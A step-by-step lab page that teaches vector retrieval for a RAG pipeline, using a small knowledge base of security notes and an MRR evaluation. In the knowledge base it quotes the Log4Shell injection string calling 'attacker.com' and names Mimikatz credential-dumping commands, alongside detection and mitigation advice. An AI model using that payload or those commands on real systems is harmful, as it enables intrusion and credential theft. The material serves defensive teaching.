# Lab — Exercise 2: Retrieval: Finding Relevant Chunks

> **How to use this page:** Read the [lecture](lecture.md) first. Then follow each step in order and write the code into your script file as you go. By the final step you have a complete, runnable Python script.

---

## Step 1: Create your script file

Create a new file called `02_retrieval.py` in this folder.

> Requires: `pip install sentence-transformers`
> No API key required.

---

## Step 2: Add the imports, knowledge base, and chunking helper

The knowledge base contains 6 security documents. The `chunk_overlap` function from Exercise 1 is reproduced here so this file runs standalone.

```python
import numpy as np
from sklearn.metrics.pairwise import cosine_similarity
from sentence_transformers import SentenceTransformer

KNOWLEDGE_BASE = {
    "mimikatz": """
Mimikatz extracts plaintext passwords and NTLM hashes from Windows LSASS memory.
Common techniques: sekurlsa::logonpasswords, lsadump::dcsync, kerberos::golden for Golden Ticket attacks.
Detection: monitor LSASS memory access by non-system processes using Sysmon Event ID 10.
Unexpected lsass.exe access from procdump, taskmgr, or unsigned binaries triggers high alerts.
Mitigations: Credential Guard, disable WDigest, Protected Users group, LSA Protection.
Audit directory service access (Event ID 4662); baseline normal replication to spot dcsync.
""",
    "log4shell": """
CVE-2021-44228 Log4Shell is a critical RCE vulnerability in Apache Log4j2 versions 2.0-beta9 through 2.14.1.
Attack vector: inject ${jndi:ldap://attacker.com/x} into any logged HTTP field.
Exploitable via User-Agent, X-Forwarded-For, or any parameter that gets logged.
No authentication required; CVSS score 10.0.
Remediation: upgrade to Log4j 2.17.1 or later.
If you cannot upgrade yet: remove the JndiLookup class from the log4j-core jar.
Detection: outbound LDAP from application servers; jndi patterns in web access logs.
""",
    "ransomware": """
Ransomware incident response: Phase 1 (0-30 min) confirm indicators and identify Patient Zero.
Do NOT reboot infected machines — memory forensics may be needed.
Phase 2 (30 min to 2 hr): isolate via VLAN not shutdown, disable compromised accounts, block C2 at perimeter.
Phase 3 (2-24 hr): remove persistence mechanisms, reset all credentials, patch initial access vector.
Phase 4 (1-7 days): restore from clean backups, prioritise critical systems, monitor for re-infection.
Phase 5: root cause analysis, update detection rules, test backup integrity.
""",
    "lateral_movement": """
Lateral movement allows attackers to progressively move through a network after initial compromise.
Detect via SMB authentication anomalies (Event ID 4624 type 3), unusual RDP connections.
PsExec and WMI remote execution are common lateral movement tools; monitor process creation.
Pass-the-Hash attacks reuse NTLM hashes without knowing plaintext passwords.
Baseline normal admin behaviour to distinguish legitimate from malicious activity.
Alert on admin tools appearing on non-admin workstations.
""",
    "phishing": """
Phishing emails impersonate trusted entities to steal credentials or deliver malware.
Identify phishing by checking SPF, DKIM, and DMARC alignment in email headers.
Inspect sender domain age and URL redirect chains for suspicious redirects.
Hash attachments and check against VirusTotal; sandbox unknown executables.
Spear-phishing targets specific individuals using OSINT from LinkedIn and social media.
Business Email Compromise (BEC) uses lookalike domains and urgency to bypass scrutiny.
""",
    "network_segmentation": """
Network segmentation limits lateral movement by dividing infrastructure into isolated zones.
DMZ hosts internet-facing services; separate VLAN for OT and ICS systems; isolated network for domain controllers.
Zero-trust architecture verifies every request and assumes breach at all times.
Microsegmentation uses host-based or gateway firewalls to restrict east-west traffic.
VLAN-based segmentation is fast to implement; SDN-based microsegmentation scales better.
Document all segment boundaries and authorised communication paths in a network diagram.
""",
}

QUERIES = [
    "how to detect LSASS memory access by attackers?",
    "what steps to take when ransomware is detected?",
    "how to limit attacker movement between network zones?",
]

def chunk_overlap(text, chunk_size=60, overlap=15):
    words = text.split()
    step = chunk_size - overlap
    chunks = []
    for i in range(0, len(words), step):
        chunk = " ".join(words[i:i + chunk_size])
        if len(chunk.split()) >= 10:
            chunks.append(chunk)
    return chunks
```

---

## Step 3: Build the vector index

Chunking all documents and encoding the resulting chunks into a single embedding matrix is Phase 1 of the RAG pipeline — done once, offline. `all_chunks` is a list of `(doc_id, chunk_text)` tuples so you can trace each vector back to its source document.

Add this to your file:

```python
model = SentenceTransformer("all-MiniLM-L6-v2")

all_chunks = []
for doc_id, text in KNOWLEDGE_BASE.items():
    for chunk in chunk_overlap(text):
        all_chunks.append((doc_id, chunk))

chunk_texts = [c[1] for c in all_chunks]
index = model.encode(chunk_texts)

print(f"Chunked {len(KNOWLEDGE_BASE)} documents -> {len(all_chunks)} chunks")
print(f"Vector index shape: {index.shape}")
```

Run your file. If you have not used this model before, for example in Lesson 4.2, it is downloaded first. You should see:

```text
Chunked 6 documents -> 12 chunks
Vector index shape: (12, 384)
```

Each document has 66 to 82 words. With 60-word chunks and a step of 45, that gives two chunks per document.

---

## Step 4: Implement the retrieve function

`retrieve` is Phase 2 — encode the query, compute cosine similarity against the full index, and return the top k `(score, doc_id, chunk_text)` tuples sorted by relevance descending.

```python
def retrieve(query, top_k=3):
    query_emb = model.encode([query])
    sims = cosine_similarity(query_emb, index)[0]
    top_indices = np.argsort(sims)[::-1][:top_k]
    return [(float(sims[i]), all_chunks[i][0], all_chunks[i][1]) for i in top_indices]
```

---

## Step 5: Run all 3 queries and print ranked results

Before you run it, decide which document should come first for each query. Then check the document name on the first line of each result.

```python
print()
for query in QUERIES:
    results = retrieve(query, top_k=3)
    print(f"Query: {query}")
    for score, doc_id, chunk in results:
        print(f"  {score:.4f} | {doc_id:<22} | {chunk[:80]}...")
    print()
```

Run your file. You should see:

```text
Query: how to detect LSASS memory access by attackers?
  0.6450 | mimikatz               | Mimikatz extracts plaintext passwords and NTLM hashes from Windows LSASS memory....
  0.3156 | lateral_movement       | Lateral movement allows attackers to progressively move through a network after ...
  0.3057 | lateral_movement       | knowing plaintext passwords. Baseline normal admin behaviour to distinguish legi...

Query: what steps to take when ransomware is detected?
  0.7156 | ransomware             | Ransomware incident response: Phase 1 (0-30 min) confirm indicators and identify...
  0.3180 | ransomware             | (2-24 hr): remove persistence mechanisms, reset all credentials, patch initial a...
  0.3041 | lateral_movement       | knowing plaintext passwords. Baseline normal admin behaviour to distinguish legi...

Query: how to limit attacker movement between network zones?
  0.4429 | network_segmentation   | Network segmentation limits lateral movement by dividing infrastructure into iso...
  0.4126 | network_segmentation   | restrict east-west traffic. VLAN-based segmentation is fast to implement; SDN-ba...
  0.3685 | lateral_movement       | Lateral movement allows attackers to progressively move through a network after ...
```

The right document is at rank 1 for all three queries. For the third query, `lateral_movement` is relevant too, and it comes third.

Do not read the scores as percentages. In the second query, a score of 0.32 belongs to the right document. In the first query, the same 0.32 belongs to a chunk about something else. Compare scores inside one query, not between queries.

---

## Step 6: Mean Reciprocal Rank evaluation (bonus)

MRR measures retrieval quality: for each query, find the rank of the first correct result and take its reciprocal (1/rank). Average across queries. MRR of 1.0 means the correct document was always at rank 1.

```python
CORRECT_DOCS = {
    QUERIES[0]: "mimikatz",
    QUERIES[1]: "ransomware",
    QUERIES[2]: "network_segmentation",
}

reciprocal_ranks = []
for query, correct in CORRECT_DOCS.items():
    results = retrieve(query, top_k=5)
    rr = 0.0
    for rank, (score, doc_id, chunk) in enumerate(results, 1):
        if doc_id == correct:
            rr = 1.0 / rank
            break
    reciprocal_ranks.append(rr)
    print(f"Query: {query[:55]:<55} | correct={correct:<22} | RR={rr:.2f}")

mrr = sum(reciprocal_ranks) / len(reciprocal_ranks)
print(f"\nMean Reciprocal Rank (MRR): {mrr:.4f}  (target >= 0.80)")

print("\n--- Exercise 2 complete. Move to 03_rag_pipeline.py ---")
```

Run your file. You should see:

```text
Query: how to detect LSASS memory access by attackers?         | correct=mimikatz               | RR=1.00
Query: what steps to take when ransomware is detected?         | correct=ransomware             | RR=1.00
Query: how to limit attacker movement between network zones?   | correct=network_segmentation   | RR=1.00

Mean Reciprocal Rank (MRR): 1.0000  (target >= 0.80)
```

The MRR is 1.0, the best possible value. Three queries that share words with the documents are an easy test, though.

> **Try a harder question:** Add this line at the end of `CORRECT_DOCS` and run the file again: `"What does zero trust mean?": "network_segmentation",`
>
> The MRR drops to 0.75, because the right document is not in the top 5. Zero trust is one sentence in a 60-word chunk about other things, and one vector has to stand for all of it. Now change `chunk_size` and `overlap` in `chunk_overlap` and compare:
>
> | `chunk_size`, `overlap` | Chunks | Rank of the right document, per question | MRR |
> |:--|--:|:--|--:|
> | 60, 15 | 12 | 1, 1, 1, not in the top 5 | 0.7500 |
> | 30, 10 | 21 | 1, 1, 1, 1 | 1.0000 |
> | 20, 5 | 27 | 1, 1, 2, 1 | 0.8750 |
>
> Smaller is not always better, and four questions are still too few to decide. Collect the questions your colleagues really ask, note the right document for each, and let the MRR choose the settings.

---

## Your completed script

At this point your file contains all the working code. If anything looks different, compare it with [solution_retrieval.py](solution_retrieval.py).

**Next step**

- [Exercise 3: The Full RAG Pipeline](../3_rag_pipeline/lecture.md)
- Back to the [lesson index](../README.md)
